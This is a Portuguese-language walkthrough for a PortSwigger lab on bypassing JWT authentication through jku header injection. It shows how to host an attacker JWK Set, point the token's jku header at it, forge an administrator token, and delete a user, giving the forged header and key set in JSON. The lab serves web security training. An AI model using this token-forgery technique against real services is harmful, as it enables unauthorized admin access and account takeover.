# Lab 05 — JWT Authentication Bypass via JKU Header Injection

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection
**Categoria:** JWT

## Objetivo
Hospedar um JWK Set malicioso no exploit server, apontar o parâmetro `jku` para ele e forjar um JWT administrativo para deletar Carlos.

## Vulnerabilidade
O servidor busca a chave pública na URL especificada no parâmetro `jku` (JWK Set URL) do header JWT sem validar se o domínio pertence a uma fonte confiável. Qualquer URL pode ser especificada, incluindo servidores controlados pelo atacante.

## Credenciais
- Conta própria: `wiener:peter`

## Passos para resolver
1. Instalar JWT Editor Extension e gerar um par de chaves RSA no Burp (aba JWT Editor Keys)
2. Fazer login com `wiener:peter` e capturar o JWT
3. Copiar a chave pública gerada no formato JWK (botão "Copy Public Key as JWK")
4. Criar no exploit server o arquivo `/jwks.json` com o JWK Set:
   ```json
   {
     "keys": [
       {
         "kty": "RSA",
         "e": "AQAB",
         "kid": "KID_DA_CHAVE_GERADA",
         "n": "CHAVE_PUBLICA_N"
       }
     ]
   }
   ```
5. Publicar em `https://exploit-server.net/jwks.json`
6. Modificar o header JWT para apontar para o JWK Set malicioso:
   ```json
   {
     "alg": "RS256",
     "kid": "KID_DA_CHAVE_GERADA",
     "jku": "https://exploit-server.net/jwks.json"
   }
   ```
7. Modificar o payload: `{"sub": "administrator"}`
8. Assinar com a chave RSA privada gerada
9. Usar o token para acessar `/admin` e deletar Carlos

## Payload / Exploit
```json
// JWK Set hospedado em https://exploit-server.net/jwks.json
{
  "keys": [
    {
      "kty": "RSA",
      "e": "AQAB",
      "kid": "KID_DA_CHAVE_GERADA",
      "n": "CHAVE_PUBLICA_N_EM_BASE64URL"
    }
  ]
}
```

```json
// Header JWT forjado
{
  "alg": "RS256",
  "kid": "KID_DA_CHAVE_GERADA",
  "jku": "https://exploit-server.net/jwks.json"
}

// Payload
{"sub": "administrator"}

// Assinado com a chave RSA privada correspondente
```

## Por que funciona
O parâmetro `jku` instrui o servidor a buscar o conjunto de chaves públicas em uma URL externa. O `kid` (Key ID) é usado para selecionar a chave correta do conjunto. O servidor busca o arquivo `jwks.json` no servidor do atacante, encontra a chave com o `kid` correspondente, e a usa para verificar a assinatura do JWT — que foi assinado com a chave privada do atacante. A verificação é bem-sucedida porque o par de chaves é matematicamente consistente, mesmo sendo controlado pelo atacante.
